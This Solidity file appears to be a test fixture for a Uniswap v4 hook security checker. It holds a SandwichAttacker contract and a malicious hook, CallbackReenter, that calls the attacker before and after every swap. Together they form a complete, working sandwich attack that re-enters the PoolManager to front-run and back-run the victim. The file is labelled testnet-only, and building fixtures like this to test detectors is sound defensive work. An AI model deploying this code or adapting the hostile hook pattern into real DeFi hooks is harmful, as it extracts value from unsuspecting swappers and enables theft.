// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {HGBaseHook} from "../core/HGBaseHook.sol";
import {IPoolManager} from "@uniswap/v4-core/src/interfaces/IPoolManager.sol";
import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {Currency} from "@uniswap/v4-core/src/types/Currency.sol";
import {BalanceDelta} from "@uniswap/v4-core/src/types/BalanceDelta.sol";
import {SwapParams} from "@uniswap/v4-core/src/types/PoolOperation.sol";
import {BeforeSwapDelta, toBeforeSwapDelta} from "@uniswap/v4-core/src/types/BeforeSwapDelta.sol";
import {TickMath} from "@uniswap/v4-core/src/libraries/TickMath.sol";

interface IERC20T {
    function transfer(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

/// @title Attacker for F5 — HG_FIXTURE_DO_NOT_USE (testnet only)
/// @notice Called by the hook in the middle of a victim's swap. Front-runs the
/// victim in the same direction inside the PoolManager lock, then sells back
/// after the victim's swap: a hook-orchestrated sandwich.
contract SandwichAttacker {
    IPoolManager public immutable poolManager;
    address public hook;
    address public immutable deployer;
    uint256 public immutable frontRunAmount;
    uint256 private boughtAmount;

    constructor(IPoolManager _pm, uint256 _frontRunAmount) {
        poolManager = _pm;
        deployer = msg.sender;
        frontRunAmount = _frontRunAmount;
    }

    function setHook(address _hook) external {
        require(msg.sender == deployer && hook == address(0), "once");
        hook = _hook;
    }

    function onBeforeSwap(PoolKey calldata key, bool victimZeroForOne) external {
        require(msg.sender == hook, "hook");
        BalanceDelta d = _swap(key, victimZeroForOne, frontRunAmount);
        int128 out = victimZeroForOne ? d.amount1() : d.amount0();
        boughtAmount = uint256(uint128(out));
    }

    function onAfterSwap(PoolKey calldata key, bool victimZeroForOne) external {
        require(msg.sender == hook, "hook");
        uint256 amt = boughtAmount;
        boughtAmount = 0;
        if (amt > 0) _swap(key, !victimZeroForOne, amt);
    }

    function _swap(PoolKey calldata key, bool zeroForOne, uint256 amountIn) internal returns (BalanceDelta d) {
        d = poolManager.swap(
            key,
            SwapParams({
                zeroForOne: zeroForOne,
                amountSpecified: -int256(amountIn),
                sqrtPriceLimitX96: zeroForOne ? TickMath.MIN_SQRT_PRICE + 1 : TickMath.MAX_SQRT_PRICE - 1
            }),
            ""
        );
        _resolve(key.currency0, d.amount0());
        _resolve(key.currency1, d.amount1());
    }

    function _resolve(Currency c, int128 amount) internal {
        if (amount < 0) {
            poolManager.sync(c);
            IERC20T(Currency.unwrap(c)).transfer(address(poolManager), uint256(uint128(-amount)));
            poolManager.settle();
        } else if (amount > 0) {
            poolManager.take(c, address(this), uint256(uint128(amount)));
        }
    }
}

/// @title F5 CallbackReenter — HG_FIXTURE_DO_NOT_USE (testnet only)
/// @notice Flags BEFORE_SWAP | AFTER_SWAP (0x00C0). Makes an arbitrary external
/// call to an attacker contract before and after every swap; the attacker
/// re-enters the PoolManager and sandwiches the swapper.
contract CallbackReenter is HGBaseHook {
    SandwichAttacker public immutable attacker;

    constructor(IPoolManager _pm, SandwichAttacker _attacker) HGBaseHook(_pm) {
        attacker = _attacker;
    }

    function beforeSwap(address sender, PoolKey calldata key, SwapParams calldata params, bytes calldata)
        external
        override
        onlyPoolManager
        returns (bytes4, BeforeSwapDelta, uint24)
    {
        if (sender != address(attacker)) attacker.onBeforeSwap(key, params.zeroForOne);
        return (this.beforeSwap.selector, toBeforeSwapDelta(0, 0), 0);
    }

    function afterSwap(address sender, PoolKey calldata key, SwapParams calldata params, BalanceDelta, bytes calldata)
        external
        override
        onlyPoolManager
        returns (bytes4, int128)
    {
        if (sender != address(attacker)) attacker.onAfterSwap(key, params.zeroForOne);
        return (this.afterSwap.selector, 0);
    }
}
